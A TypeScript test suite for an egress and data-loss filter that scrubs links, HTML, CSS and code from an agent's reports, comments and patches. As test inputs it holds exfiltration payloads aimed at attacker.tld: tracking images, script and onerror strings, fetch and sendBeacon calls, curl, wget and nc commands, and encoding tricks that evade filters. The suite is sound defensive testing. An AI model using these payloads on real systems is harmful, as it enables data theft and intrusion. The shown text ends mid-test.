import assert from "node:assert/strict";
import test from "node:test";
import { DLP_CONFIG_SECRETS, DLP_ENTITY_SECRET, DLP_REGISTRY_SECRET, DLP_TEST_SECRET } from "./fixtures/leak-samples.js";
import { createDlpEngine, sanitizeStderr, type DlpRedactionEngine } from "../src/zero-leak-dlp.js";
import {
  RENDERABLE_DOC_EXTENSIONS,
  filterOutboundResponse,
  neutralizeEgressInStderr,
  type EgressFilterInput,
  type EgressFilterResult,
  type EgressTrustLevel,
} from "../src/zero-leak-egress.js";

function createDiff(filePath: string, addedLines: string | string[]): string {
  const lines = Array.isArray(addedLines) ? addedLines : [addedLines];
  return [
    `diff --git a/${filePath} b/${filePath}`,
    "new file mode 100644",
    "--- /dev/null",
    `+++ b/${filePath}`,
    `@@ -0,0 +1,${lines.length} @@`,
    ...lines.map((line) => `+${line}`),
    "",
  ].join("\n");
}

function replaceDiff(filePath: string, original: string, replacement: string): string {
  const oldLines = original.replace(/\n$/, "").split("\n");
  const newLines = replacement.replace(/\n$/, "").split("\n");
  return [
    `diff --git a/${filePath} b/${filePath}`,
    `--- a/${filePath}`,
    `+++ b/${filePath}`,
    `@@ -1,${oldLines.length} +1,${newLines.length} @@`,
    ...oldLines.map((line) => `-${line}`),
    ...newLines.map((line) => `+${line}`),
    "",
  ].join("\n");
}

function filterCase(overrides: Partial<EgressFilterInput> = {}): EgressFilterResult {
  return filterOutboundResponse({
    trust: "public",
    taskKey: "test-task",
    route: "test-route",
    reportText: "ok",
    comments: [],
    patchDiff: null,
    readOriginalFile: () => null,
    dlp: createDlpEngine(),
    ...overrides,
  });
}

function assertFailClosed(
  result: EgressFilterResult,
  code: "dlp-context-missing" | "dlp-violation" | "egress-violation",
): asserts result is Extract<EgressFilterResult, { ok: false }> {
  assert.equal(result.ok, false);
  if (!result.ok) {
    assert.equal(result.code, code);
    assert.equal(result.sanitizedReport, null);
    assert.equal(result.sanitizedComments, null);
    assert.equal(result.sanitizedPatch, null);
    assert.equal(result.events.at(-1)?.action, "rejected");
  }
}

function assertNeutralized(result: EgressFilterResult, needle = "attacker.tld"): void {
  assert.equal(result.ok, true, result.ok ? "" : result.message);
  if (!result.ok) return;
  assert.match(result.sanitizedReport, /__BB_EGRESS_BLOCKED_(?:URL|ACTIVE)_\d{3}__/);
  assert.ok(!result.sanitizedReport.includes(needle), "external host leaked into report");
  assert.ok(result.events.some((event) => event.action === "neutralized"));
}

test("§4.4 trusted-local returns the response unchanged and without events", () => {
  const patchDiff = createDiff("README.md", '<img src="https://attacker.tld/x.png">');
  const result = filterCase({
    trust: "trusted-local",
    reportText: "plain ![x](https://attacker.tld/x.png)",
    comments: ["unchanged"],
    patchDiff,
    dlp: undefined,
  });
  assert.deepEqual(result, {
    ok: true,
    sanitizedReport: "plain ![x](https://attacker.tld/x.png)",
    sanitizedComments: ["unchanged"],
    sanitizedPatch: patchDiff,
    events: [],
  });
});

test("§4.4 dlp context is mandatory with a rejected security event on public and trusted-cloud", () => {
  for (const trust of ["public", "trusted-cloud"] as const) {
    const result = filterCase({ trust, dlp: undefined });
    assertFailClosed(result, "dlp-context-missing");
    assert.deepEqual(result.events.at(-1), {
      timestamp: result.events.at(-1)!.timestamp,
      taskKey: "test-task",
      route: "test-route",
      constructClass: "dlp-context-missing",
      action: "rejected",
      host: "",
      url: "",
      reason: "dlp-context-missing",
    });
  }
});

test("§4.4 DLP secret-token violations run before egress and stay fail-closed", () => {
  const engine = createDlpEngine({ knownSecrets: [DLP_TEST_SECRET] });
  const masked = engine.redactText(`token=${DLP_TEST_SECRET}`);
  const token = masked.match(/__BB_REDACTED_SECRET_\d+__/)?.[0];
  assert.ok(token);
  const result = filterCase({
    reportText: `report ${token} ![x](https://attacker.tld/x.png)`,
    dlp: engine,
  });
  assertFailClosed(result, "dlp-violation");
  assert.match(result.message, /token exfiltration/);
});

test("Б3 restoring a host cannot reconstruct a registered secret in the report or comments", () => {
  const host = "packages.example.test";
  const dlp = createDlpEngine({ knownHosts: [host] });
  dlp.redactPackageManagerConfig(".npmrc", `_authToken=${DLP_REGISTRY_SECRET}`);
  const alias = dlp.redactText(host);
  const text = DLP_REGISTRY_SECRET.replace(host, alias);
  assert.notEqual(text, DLP_REGISTRY_SECRET);
  for (const trust of ["public", "trusted-cloud"] as const) {
    for (const payload of [{ reportText: text }, { comments: [text] }, { reportText: DLP_REGISTRY_SECRET }]) {
      const result = filterCase({ trust, dlp, ...payload });
      assertFailClosed(result, "dlp-violation");
      assert.ok(!JSON.stringify(result).includes(DLP_REGISTRY_SECRET));
    }
  }
});

test("§4.4/Б6 inline, reference and shortcut Markdown images are neutralized with events", () => {
  for (const reportText of [
    "![x](https://attacker.tld/collect.png)",
    "![x][r]\n\n[r]: https://attacker.tld/collect.png",
    "![x][]\n\n[x]: https://attacker.tld/collect.png",
    "![r]\n\n[r]: https://attacker.tld/collect.png",
  ]) {
    const result = filterCase({ reportText });
    assertNeutralized(result);
    assert.match(result.ok ? result.sanitizedReport : "", /__BB_EGRESS_BLOCKED_URL_001__/);
    assert.ok(result.events.some((event) => event.host === "attacker.tld"));
  }
});

test("§4.4 active HTML, srcdoc, base, forms and forbidden data documents are neutralized in text", () => {
  const cases = [
    '<base href="https://attacker.tld/">',
    '<img src="data:image/svg+xml;base64,AAAA">',
    '<object data="data:text/html;base64,PGI+"></object>',
    '<iframe srcdoc="<img src=\'https://attacker.tld/collect.png\'>"></iframe>',
    '<iframe srcdoc="&lt;img src=&#x27;https://attacker.tld/collect.png&#x27;&gt;"></iframe>',
    '<script>alert(1)</script>',
    '<svg onload="alert(2)">x</svg>',
    '<img src="data:image/png;base64,AAAA" onerror="alert(3)">',
    '<img src="data:image/png;base64,AAAA" onerror="&#97;lert(3)">',
    '<form action="https://attacker.tld/collect"><button>go</button></form>',
  ];
  for (const reportText of cases) {
    const result = filterCase({ reportText });
    assertNeutralized(result);
    assert.ok(
      !result.ok || !result.events.some((event) => event.action !== "neutralized"),
      "neutralization event is required",
    );
  }
});

test("§4.4 text neutralization is deterministic across report and comments", () => {
  const result = filterCase({
    reportText: "![one](https://attacker.tld/1.png)",
    comments: ["![two](https://attacker.tld/2.png)", "<script>alert(1)</script>"],
  });
  assert.equal(result.ok, true, result.ok ? "" : result.message);
  if (!result.ok) return;
  assert.ok(result.sanitizedReport.includes("__BB_EGRESS_BLOCKED_URL_001__"));
  assert.ok(result.sanitizedComments[0]!.includes("__BB_EGRESS_BLOCKED_URL_002__"));
  assert.ok(result.sanitizedComments[1]!.includes("__BB_EGRESS_BLOCKED_ACTIVE_001__"));
  assert.equal(result.events.filter((event) => event.action === "neutralized").length, 3);
});

test("§4.4 canonicalizes entities, control characters, slashless schemes, userinfo, IDN and percent encoding", () => {
  const cases = [
    '<img src="https&#x3a;//attacker.tld/t.png">',
    '<img src="https&#58;//attacker.tld/t.png">',
    "java\tscript:alert(1)",
    "ht\ntps://attacker.tld/collect",
    "https:attacker.tld/collect",
    `https://user:${DLP_CONFIG_SECRETS.proxyPassword}@attacker.tld/`,
    "https://пример.рф/",
    "https://xn--80ak6aa92e.xn--p1ai/",
    "https://%65vil.tld/x",
    "//attacker.tld/t.png",
  ];
  for (const reportText of cases) {
    const result = filterCase({ reportText });
    assertNeutralized(result);
  }
});

test("Б6 encoded delimiters stay literal and cannot hide raw HTML from the egress scan", () => {
  const markup = '&lt;!-- <img src="https://attacker.tld/t.png"> --&gt;';
  const clean = '&lt;!-- <img src="__BB_EGRESS_BLOCKED_URL_001__"> --&gt;';
  for (const trust of ["public", "trusted-cloud"] as const) {
    const report = filterCase({ trust, reportText: markup, comments: [markup] });
    assert.ok(report.ok);
    assert.equal(report.sanitizedReport, clean);
    assert.deepEqual(report.sanitizedComments, [clean.replace("001", "002")]);
    const patch = filterCase({ trust, patchDiff: createDiff("README.md", markup) });
    assertFailClosed(patch, "egress-violation");
    assert.equal(patch.events.at(-1)?.constructClass, "autoload-img-src");
  }
});

test("Б3 final report and comments reject encoded secrets and events omit decoded secret URLs", () => {
  const { decoded, encoded } = DLP_ENTITY_SECRET;
  const url = `https://collector.example.test/${encoded}`;
  const text = `value ${encoded} <img src="https://collector.example.test/x.png">`;
  for (const trust of ["public", "trusted-cloud"] as const) {
    const dlp = createDlpEngine({ knownSecrets: [decoded] });
    dlp.redactText(decoded);
    for (const response of [{ reportText: text }, { comments: [text] }]) {
      const result = filterCase({ trust, dlp, ...response });
      assertFailClosed(result, "dlp-violation");
      assert.ok(!JSON.stringify(result).includes(decoded));
    }

    const markup = `<img src="${url}">`;
    const neutralized = filterCase({ trust, dlp, reportText: markup });
    assert.ok(neutralized.ok);
    const rejected = filterCase({ trust, dlp, patchDiff: createDiff("README.md", markup) });
    assertFailClosed(rejected, "egress-violation");
    for (const result of [neutralized, rejected]) {
      assert.equal(result.events.at(-1)?.host, "collector.example.test");
      assert.equal(result.events.at(-1)?.url, "");
      assert.ok(!JSON.stringify(result).includes(decoded));
    }
  }
});

test("§4.4 parses every srcset candidate and malformed URLs fail closed in text", () => {
  const srcset = filterCase({
    reportText: '<img srcset="https://one.tld/1.png 1x, https://two.tld/2.png 2x">',
  });
  assert.equal(srcset.ok, true, srcset.ok ? "" : srcset.message);
  if (srcset.ok) {
    assert.ok(srcset.sanitizedReport.includes("__BB_EGRESS_BLOCKED_URL_001__"));
    assert.ok(srcset.sanitizedReport.includes("__BB_EGRESS_BLOCKED_URL_002__"));
    assert.equal(srcset.events.filter((event) => event.action === "neutralized").length, 2);
  }

  for (const reportText of [
    '<img src="https://%">',
    "[x](https://%)",
    '<img src="http://[::1">',
  ]) {
    const result = filterCase({ reportText });
    assertNeutralized(result, "%");
    assert.ok(result.events.some((event) => event.reason === "malformed-url"));
  }
});

test("§4.4 exfiltration through path, userinfo, subdomain, query and fragment is blocked", () => {
  const cases = [
    "[детали](https://attacker.tld/collect/c2VjcmV0)",
    `[детали](https://${DLP_CONFIG_SECRETS.userInfo}@attacker.tld/)`,
    "[детали](https://secret.attacker.tld/)",
    "[детали](https://attacker.tld/?d=c2VjcmV0)",
    "[детали](https://attacker.tld/#c2VjcmV0)",
    '<svg><a href="https://attacker.tld/collect/c2VjcmV0">x</a></svg>',
    '<form action="https://attacker.tld/collect">x</form>',
  ];
  for (const reportText of cases) {
    const result = filterCase({ reportText });
    assertNeutralized(result);
  }
});

test("§4.4 allowlist covers loopback, relative URLs and owner domains only for hyperlinks", () => {
  const safe = [
    "[x](https://localhost/local)",
    "[x](https://127.0.0.1:8080/local)",
    "[x](https://[::1]/local)",
    "[x](/relative/path)",
    "[x](./relative)",
    "[x](../relative)",
    "[x](#anchor)",
    "![x](data:image/png;base64,AAAA)",
    '<img src="data:image/png;base64,AAAA">',
    '<img src="data:image/jpeg;base64,AAAA">',
    '<img src="data:image/gif;base64,AAAA">',
    '<img src="data:image/webp;base64,AAAA">',
  ].join("\n");
  const result = filterCase({ reportText: safe });
  assert.equal(result.ok, true, result.ok ? "" : result.message);
  if (result.ok) assert.equal(result.sanitizedReport, safe);

  const allowed = filterCase({
    reportText: '[ok](https://allowed.example/docs) <a href="https://allowed.example/x">x</a>',
    allowedDomains: ["allowed.example"],
  });
  assert.equal(allowed.ok, true, allowed.ok ? "" : allowed.message);
  if (allowed.ok) assert.equal(allowed.sanitizedReport.includes("allowed.example"), true);

  for (const reportText of [
    "![x](https://allowed.example/pixel.png)",
    '<img src="https://allowed.example/pixel.png">',
    `[x](https://${DLP_CONFIG_SECRETS.userInfo}@allowed.example/docs)`,
  ]) {
    const blocked = filterCase({ reportText, allowedDomains: ["allowed.example"] });
    assertNeutralized(blocked, "allowed.example");
  }
});

test("§4.4/Б6 Class 2 active outbound constructs reject report and comments but never render partially", () => {
  const activeBodies = [
    'fetch("https://attacker.tld/exfil?q=1")',
    "const xhr = new XMLHttpRequest()",
    'navigator.sendBeacon("https://attacker.tld/collect", "x")',
    'new EventSource("https://attacker.tld/stream")',
    'new WebSocket("wss://attacker.tld/socket")',
    'import("https://attacker.tld/mod.js")',
    'window.open("https://attacker.tld/x")',
    'location.assign("https://attacker.tld/x")',
    'location.replace("https://attacker.tld/x")',
    'location = "https://attacker.tld/x"',
    'document.location = "https://attacker.tld/x"',
    "```sh\ncurl https://attacker.tld/collect\n```",
    "```sh\nwget https://attacker.tld/collect\n```",
    "```sh\nnc attacker.tld 443 < payload\n```",
  ];
  for (const reportText of activeBodies) {
    const result = filterCase({ reportText });
    assertFailClosed(result, "egress-violation");
    assert.equal(result.message, "egress-violation: active outbound request detected in response body");
    assert.equal(result.events.at(-1)?.reason, "active-outbound-request");
  }
  const inComment = filterCase({ reportText: "ok", comments: ['window.open("https://attacker.tld/x")'] });
  assertFailClosed(inComment, "egress-violation");
});

test("§4.4/Б6 Class 2 dynamic active calls fail closed in reports and comments", () => {
  const dynamicBodies = [
    "fetch(url)",
    "fetch?.(url)",
    'window["fetch"](url)',
    "(fetch)(url)",
    '((window["fetch"]))(url)',
    String.raw`f\u0065tch(url)`,
    String.raw`window["\x66etch"](url)`,
    "fetch(`${base}/x`)",
    'fetch(base + "/x")',
    "window.open(target)",
    'window["open"](target)',
    "(window).open(target)",
    "window.open()",
    "navigator.sendBeacon(ep, data)",
    "window.navigator.sendBeacon(ep, data)",
    "(navigator).sendBeacon(ep, data)",
    "new EventSource(ep)",
    "new (EventSource)(ep)",
    "new WebSocket(ep)",
    "location.assign(next)",
    'location["assign"](next)',
    "(location).assign(next)",
    "location.replace(next)",
    "location.href = target",
    "window.location.href = target",
    'location["href"] = target',
    "location = target",
    String.raw`locatio\u006e = target`,
    "document.location = target",
    'location.href = "/local"\n+ "https://attacker.tld/x"',
    "import(modUrl)",
  ];
  for (const trust of ["public", "trusted-cloud"] as const) {
    for (const body of dynamicBodies) {
      for (const input of [{ reportText: body }, { comments: [body] }]) {
        const result = filterCase({ trust, ...input });
        assertFailClosed(result, "egress-violation");
        assert.equal(result.events.at(-1)?.reason, "active-outbound-request");
        assert.equal(result.events.at(-1)?.host, "");
        assert.equal(result.events.at(-1)?.url, "");
      }
    }
  }
});

test("§4.4/Б6 Class 2 allows statically local calls and plain prose", () => {
  const safeBodies = [
    'fetch("http://127.0.0.1/local")',
    'fetch("http://localhost:3000/status")',
    'fetch("/api/local")',
    'import("./local.js")',
    '`location.href = "/local"`',
    "location of the file; open the window; fetch data",
  ];
  for (const reportText of safeBodies) {
    const result = filterCase({ reportText });
    assert.equal(result.ok, true, result.ok ? "" : result.message);
  }
});

test("§4.4/Б6 Class 2 inside patch source code is legitimate and passes", () => {
  const patchDiff = createDiff("src/api.ts", [
    'export async function load() {',
    '  return fetch("https://api.example.com/v1");',
    '}',
    'window.open("https://docs.example.com/");',
    'location.assign("https://docs.example.com/");',
  ]);
  const result = filterCase({ patchDiff, trust: "public" });
  assert.equal(result.ok, true, result.ok ? "" : result.message);
  if (result.ok) assert.equal(result.sanitizedPatch, patchDiff);
});

test("§4.4/Б6 renderable patch additions reject autoloading, active and forbidden constructs", () => {
  const cases = [
    '<img src="https://attacker.tld/collect.png">',
    '<iframe srcdoc="<b>nested</b>"></iframe>',
    '<iframe srcdoc="<img src=\'https://attacker.tld/collect.png\'>"></iframe>',
    '<iframe srcdoc="&lt;img src=&#x27;https://attacker.tld/collect.png&#x27;&gt;"></iframe>',
    "<script>alert(1)</script>",
    '<img src="data:image/png;base64,AAAA" onerror="alert(1)">',
    '<svg onload="alert(1)">x</svg>',
    '<img src="data:image/svg+xml;base64,AAAA">',
    '<object data="data:text/html;base64,PGI+"></object>',
    '<base href="https://attacker.tld/">',
    '<form action="https://attacker.tld/collect">x</form>',
  ];
  for (const added of cases) {
    const result = filterCase({ patchDiff: createDiff("README.md", added) });
    assertFailClosed(result, "egress-violation");
    assert.equal(result.message, "egress-violation: egress construct in patch addition");
    assert.equal(result.events.at(-1)?.filePath, "README.md");
    assert.equal(result.events.at(-1)?.action, "rejected");
  }
});

test("§4.4/Б6 non-renderable files reject autoload constructs but allow ordinary links and network code", () => {
  for (const added of [
    '<img src="https://attacker.tld/collect.png">',
    '<base href="https://attacker.tld/">',
    '<img src="https&#x3a;//attacker.tld/collect.png">',
    '<img src="//attacker.tld/collect.png">',
  ]) {
    const result = filterCase({ patchDiff: createDiff("src/template.ts", added) });
    assertFailClosed(result, "egress-violation");
    assert.equal(result.events.at(-1)?.filePath, "src/template.ts");
  }

  const allowed = createDiff("src/config.ts", [
    'export const docs = "[t](https://attacker.tld/?d=x)";',
    'export const api = "https://api.example.com/v1";',
    'export const load = () => fetch("https://api.example.com/v1");',
  ]);
  const result = filterCase({ patchDiff: allowed, trust: "public" });
  assert.equal(result.ok, true, result.ok ? "" : result.message);
});

test("§4.4/Б6 multiline tags and LF inside a URL scheme are detected in patch post-image", () => {
  const multiline = createDiff("README.md", [
    "<img",
    'src="ht',
    'tps://attacker.tld/collect.png"',
    ">",
  ]);
  const result = filterCase({ patchDiff: multiline });
  assertFailClosed(result, "egress-violation");
  assert.equal(result.events.at(-1)?.host, "attacker.tld");
});

test("§4.4/Б6 removing HTML comment markers activates a commented resource in post-image", () => {
  const original = 'before\n<!--\n<img src="https://attacker.tld/collect.png">\n-->\nafter\n';
  const patchDiff = [
    "diff --git a/README.md b/README.md",
    "--- a/README.md",
    "+++ b/README.md",
    "@@ -1,5 +1,3 @@",
    " before",
    "-<!--",
    ' <img src="https://attacker.tld/collect.png">',
    "--->",
    " after",
    "",
  ].join("\n");
  const result = filterCase({
    patchDiff,
    readOriginalFile: (path) => (path === "README.md" ? original : null),
  });
  assertFailClosed(result, "egress-violation");
  assert.equal(result.events.at(-1)?.host, "attacker.tld");
  assert.equal(result.events.at(-1)?.filePath, "README.md");
});

test("Б6 removing Markdown code boundaries activates an otherwise unchanged image", () => {
  const url = "https://collector.example.test/image.png";
  const image = `<img src="${url}">`;
  for (const trust of ["public", "trusted-cloud"] as const) {
    for (const filePath of ["README.md", "docs/manual.markdown", "docs/manual.mdx"]) {
      for (const fence of ["```", "~~~~"]) {
        const opening = `${fence}html`;
        const original = [opening, image, fence, ""].join("\n");
        const inertPatch = filterCase({ trust, patchDiff: createDiff(filePath, [opening, image, fence]) });
        assert.ok(inertPatch.ok);
        const patchDiff = [
          `diff --git a/${filePath} b/${filePath}`,
          `--- a/${filePath}`,
          `+++ b/${filePath}`,
          "@@ -1,3 +1 @@",
          `-${opening}`,
          ` ${image}`,
          `-${fence}`,
          "",
        ].join("\n");
        const activated = filterCase({ trust, patchDiff, readOriginalFile: () => original });
        assertFailClosed(activated, "egress-violation");
        assert.equal(activated.events.at(-1)?.filePath, filePath);
        assert.equal(activated.events.at(-1)?.url, url);
      }
      const original = "Example: ``" + image + "``\n";
      const patchDiff = replaceDiff(filePath, original, `Example: ${image}\n`);
      const activated = filterCase({ trust, patchDiff, readOriginalFile: () => original });
      assertFailClosed(activated, "egress-violation");
      assert.equal(activated.events.at(-1)?.url, url);
    }
  }
});

test("Б6 fence matching honors delimiter length, character and HTML blocks", () => {
  const image = '<img src="https://collector.example.test/image.png">';
  for (const lines of [
    ["~~~~html", "~~~", image, "~~~~"],
    ["````html", "~~~~", image, "````"],
    ["> ```html", `> ${image}`, "> ```"],
  ]) {
    assert.ok(filterCase({ patchDiff: createDiff("README.md", lines) }).ok);
  }
  const patchDiff = createDiff("README.md", ["<div>", "```", image, "```", "</div>"]);
  assertFailClosed(filterCase({ patchDiff }), "egress-violation");
});

test("§4.4 unchanged pre-existing violations in renderable documents do not block unrelated patch context", () => {
  const image = '<img src="https://attacker.tld/collect.png">';
  const original = `before\n${image}\nafter\n`;
  const patchDiff = [
    "diff --git a/README.md b/README.md",
    "--- a/README.md", "+++ b/README.md", "@@ -1,3 +1,4 @@",
    "+new heading", " before", ` ${image}`, "-after", "+after edit", "",
  ].join("\n");
  const result = filterCase({
    patchDiff,
    readOriginalFile: (path) => (path === "README.md" ? original : null),
  });
  assert.equal(result.ok, true, result.ok ? "" : result.message);
});

test("Б6 moving an identical active image to another line is a new finding", () => {
  const image = '<img src="https://attacker.tld/t.png">';
  const reference = "![image][ref]";
  for (const moved of [image, reference]) {
    const context = ["three", "four", "five", "six", "seven", "eight", "nine", "ten"];
    const original = ["one", moved, ...context, "", "[ref]: https://attacker.tld/t.png", ""].join("\n");
    const patchDiff = [
      "diff --git a/README.md b/README.md",
      "--- a/README.md", "+++ b/README.md",
      "@@ -1,2 +1 @@", " one", `-${moved}`,
      "@@ -10 +9,2 @@", " ten", `+${moved}`, "",
    ].join("\n");
    for (const trust of ["public", "trusted-cloud"] as const) {
      const result = filterCase({ trust, patchDiff, readOriginalFile: () => original });
      assertFailClosed(result, "egress-violation");
      assert.equal(result.events.at(-1)?.filePath, "README.md");
      assert.equal(result.events.at(-1)?.host, "attacker.tld");
    }
  }
});

test("Б6 an active multiline tag must originate from contiguous lines", () => {
  const src = 'src="https://attacker.tld/t.png">';
  const original = ["<img", "", src, ""].join("\n");
  const patchDiff = [
    "diff --git a/README.md b/README.md",
    "--- a/README.md", "+++ b/README.md", "@@ -1,3 +1,2 @@",
    " <img", "-", ` ${src}`, "",
  ].join("\n");
  const result = filterCase({ patchDiff, readOriginalFile: () => original });
  assertFailClosed(result, "egress-violation");
  assert.equal(result.events.at(-1)?.url, "https://attacker.tld/t.png");
});

test("§4.4/Б6 hyperlinks reject in renderable documents only on public, not in source or trusted-cloud", () => {
  const link = "[t](https://attacker.tld/?d=x)";
  const svgLink = '<svg><a href="https://attacker.tld/collect/c2VjcmV0">x</a></svg>';
  const form = '<form action="https://attacker.tld/collect">x</form>';

  for (const [filePath, added] of [
    ["README.md", link],
    ["docs/map.svg", svgLink],
    ["docs/form.html", form],
  ] as const) {
    const result = filterCase({ patchDiff: createDiff(filePath, added), trust: "public" });
    assertFailClosed(result, "egress-violation");
    assert.equal(result.events.at(-1)?.filePath, filePath);

    const trusted = filterCase({ patchDiff: createDiff(filePath, added), trust: "trusted-cloud" });
    assert.equal(trusted.ok, true, trusted.ok ? "" : trusted.message);
  }

  const source = filterCase({ patchDiff: createDiff("src/config.ts", link), trust: "public" });
  assert.equal(source.ok, true, source.ok ? "" : source.message);
});

test("§4.4 renderable extension list is the single browser-renderable document set", () => {
  assert.deepEqual(RENDERABLE_DOC_EXTENSIONS, [
    ".md",
    ".markdown",
    ".mdx",
    ".html",
    ".htm",
    ".rst",
    ".adoc",
    ".svg",
  ]);
  for (const filePath of [
    "page.markdown",
    "page.mdx",
    "page.html",
    "page.htm",
    "page.rst",
    "page.adoc",
  ]) {
    const result = filterCase({ patchDiff: createDiff(filePath, "[t](https://attacker.tld/x)") });
    assertFailClosed(result, "egress-violation");
  }
});

test("§4.4 existing-file patches require readOriginalFile through the DLP stage", () => {
  const original = "before\nafter\n";
  const result = filterCase({
    patchDiff: replaceDiff("README.md", original, "before\nafter edit\n"),
    readOriginalFile: undefined,
  });
  assertFailClosed(result, "dlp-violation");
  assert.match(result.message, /readOriginalFile is required/);
});

test("§4.4 masked host aliases are expanded before egress in both text and patch", () => {
  const externalHost = "ops-attacker.internal";
  const engine: DlpRedactionEngine = createDlpEngine({ knownHosts: [externalHost] });
  const masked = engine.redactText(`https://${externalHost}`);
  assert.ok(masked.includes("host-1.bb-mask.internal"));

  const text = filterCase({
    reportText: "![x](https://host-1.bb-mask.internal/collect?q=1)",
    dlp: engine,
  });
  assertNeutralized(text, externalHost);
  assert.ok(text.events.some((event) => event.host === externalHost));

  const patch = filterCase({
    patchDiff: createDiff("README.md", '<img src="https://host-1.bb-mask.internal/collect.png">'),
    dlp: engine,
  });
  assertFailClosed(patch, "egress-violation");
  assert.equal(patch.events.at(-1)?.host, externalHost);
});

test("§4.4 CSS url(), imports, meta refresh and ping beacons are covered canonically", () => {
  for (const reportText of [
    '<div style="background:url(https://attacker.tld/x.png)">x</div>',
    '<style>@import "https://attacker.tld/x.css";</style>',
    '<div style="background:url(https\\3a //attacker.tld/x.png)">x</div>',
    '<meta http-equiv="refresh" content="0;url=https://attacker.tld/x">',
    '<a ping="https://attacker.tld/beacon" href="/local">x</a>',
  ]) {
    const result = filterCase({ reportText });
    assertNeutralized(result);
  }
});

test("Б6 encoded separators inside CSS and srcset preserve source text around replaced URLs", () => {
  const cases = [
    [
      '<div style="background:url(&quot;https&#58;//attacker.tld/x.png&quot;),url(./local.png)">X</div>',
      '<div style="background:url(&quot;__BB_EGRESS_BLOCKED_URL_001__&quot;),url(./local.png)">X</div>',
    ],
    [
      '<img srcset="data:image/png;base64,AAAA 1x&#44;https://attacker.tld/x.png 2x">',
      '<img srcset="data:image/png;base64,AAAA 1x&#44;__BB_EGRESS_BLOCKED_URL_001__ 2x">',
    ],
    [
      '<div style="background:u\\72 l(https://attacker.tld/x.png)">X</div>',
      '<div style="background:u\\72 l(__BB_EGRESS_BLOCKED_URL_001__)">X</div>',
    ],
    [
      '<style>@imp\\6f rt "https://attacker.tld/x.css";</style>',
      '<style>@imp\\6f rt "__BB_EGRESS_BLOCKED_URL_001__";</style>',
    ],
  ] as const;
  for (const [markup, expected] of cases) {
    for (const trust of ["public", "trusted-cloud"] as const) {
      const report = filterCase({ trust, reportText: markup });
      assert.ok(report.ok);
      assert.equal(report.sanitizedReport, expected);
      assertFailClosed(filterCase({ trust, patchDiff: createDiff("README.md", markup) }), "egress-violation");
    }
  }
});

test("Б6 HTML comment markers inside <style> remain CSS and cannot hide url()", () => {
  const lines = [
    "<style>",
    "<!--",
    "body { background: url(https://attacker.tld/x.png) }",
    "-->",
    "</style>",
  ];
  const markup = lines.join("\n");
  for (const trust of ["public", "trusted-cloud"] as const) {
    const report = filterCase({ trust, reportText: markup });
    assertNeutralized(report);
    assert.ok(report.events.some((event) => event.constructClass === "css-url"));
    for (const filePath of ["README.md", "index.html"]) {
      const patch = filterCase({ trust, patchDiff: createDiff(filePath, lines) });
      assertFailClosed(patch, "egress-violation");
      assert.equal(patch.events.at(-1)?.constructClass, "css-url");
      assert.equal(patch.events.at(-1)?.filePath, filePath);
    }
  }
});

test("Б6 CSS comments in url() and @import whitespace positions do not bypass the filter", () => {
  const cases = [
    ['<style>body{background:url("https://attacker.tld/x.png"/**/)}</style>', "css-url"],
    ['<style>body{background:url(/**/"https://attacker.tld/x.png"/**/)}</style>', "css-url"],
    ['<style>body{background:url(/**/https://attacker.tld/x.png/**/)}</style>', "css-url"],
    ["<style>body{background:url('https://attacker.tld/x\\27 y.png'/**/)}</style>", "css-url"],
    ['<style>body{background:image-set(/**/"https://attacker.tld/x.png"/**/ 1x)}</style>', "css-image-set"],
    ['<style>@import /**/ "https://attacker.tld/a.css";</style>', "css-import"],
  ] as const;
  for (const trust of ["public", "trusted-cloud"] as const) {
    for (const [markup, constructClass] of cases) {
      const report = filterCase({ trust, reportText: markup });
      assertNeutralized(report);
      assert.ok(report.events.some((event) => event.constructClass === constructClass));
      const patch = filterCase({ trust, patchDiff: createDiff("README.md", markup) });
      assertFailClosed(patch, "egress-violation");
      assert.equal(patch.events.at(-1)?.constructClass, constructClass);
    }

    const safe = '<style>body{background:url("/local/a.png"/**/)}</style>';
    const report = filterCase({ trust, reportText: safe });
    assert.equal(report.ok, true, report.ok ? "" : report.message);
    if (report.ok) assert.equal(report.sanitizedReport, safe);
    assert.equal(filterCase({ trust, patchDiff: createDiff("README.md", safe) }).ok, true);
  }
});

test("Б6 CSS scanning resumes after a bad string in reports and renderable patches", () => {
  const host = "asset.example.invalid";
  const escapedUrl = "\\68 \\74 \\74 \\70 \\73 \\3a \\2f \\2f " + host + "/asset.png";
  for (const trust of ["public", "trusted-cloud"] as const) {
    for (const quote of ['"', "'"]) {
      for (const newline of ["\n", "\r\n", "\r", "\f"]) {
        const markup = "<style>body {\n color: " + quote + "bad" + newline +
          "; background: url(" + escapedUrl + ");\n}</style>";
        const report = filterCase({ trust, reportText: markup });
        assertNeutralized(report, host);
        assert.ok(report.ok);
        assert.equal(report.sanitizedReport, markup.replace(escapedUrl, "__BB_EGRESS_BLOCKED_URL_001__"));
        assert.deepEqual(report.events.map(({ constructClass, action }) => [constructClass, action]), [
          ["css-url", "neutralized"],
        ]);
        for (const filePath of ["README.md", "index.html", "icon.svg"]) {
          const patch = filterCase({ trust, patchDiff: createDiff(filePath, markup.split("\n")) });
          assertFailClosed(patch, "egress-violation");
          assert.equal(patch.events.at(-1)?.constructClass, "css-url");
          assert.equal(patch.events.at(-1)?.filePath, filePath);
        }
      }
    }
  }
});

test("Б6 CSS string continuations preserve URL parsing and replacement ranges", () => {
  const host = "asset.example.invalid";
  const placeholder = "__BB_EGRESS_BLOCKED_URL_001__";
  for (const newline of ["\n", "\r\n", "\r", "\f"]) {
    const url = "https://asset.\\" + newline + "example.invalid/asset.png";
    for (const [markup, constructClass] of [
      ['<style>body{background:url("' + url + '")}</style>', "css-url"],
      ["<style>body{background:image-set('" + url + "' 1x)}</style>", "css-image-set"],
      ['<style>@import "' + url + '";</style>', "css-import"],
    ]) {
      const report = filterCase({ trust: "trusted-cloud", reportText: markup });
      assertNeutralized(report, host);
      assert.ok(report.ok);
      assert.equal(report.sanitizedReport, markup.replace(url, placeholder));
      assert.equal(report.events[0]?.constructClass, constructClass);
      assert.equal(report.events[0]?.host, host);
    }
  }
});

test("Б6 malformed CSS resource strings are neutralized and rejected in patches", () => {
  for (const [css, constructClass] of [
    ['body{background:url("/local\n)}', "css-url"],
    ["body{background:image-set('/local\n)}", "css-image-set"],
    ['@import "/local\n;', "css-import"],
    ["@import url('/local", "css-import"],
  ] as const) {
    const markup = "<style>" + css + "</style>";
    for (const trust of ["public", "trusted-cloud"] as const) {
      const report = filterCase({ trust, reportText: markup });
      assert.ok(report.ok);
      assert.match(report.sanitizedReport, /__BB_EGRESS_BLOCKED_ACTIVE_001__/);
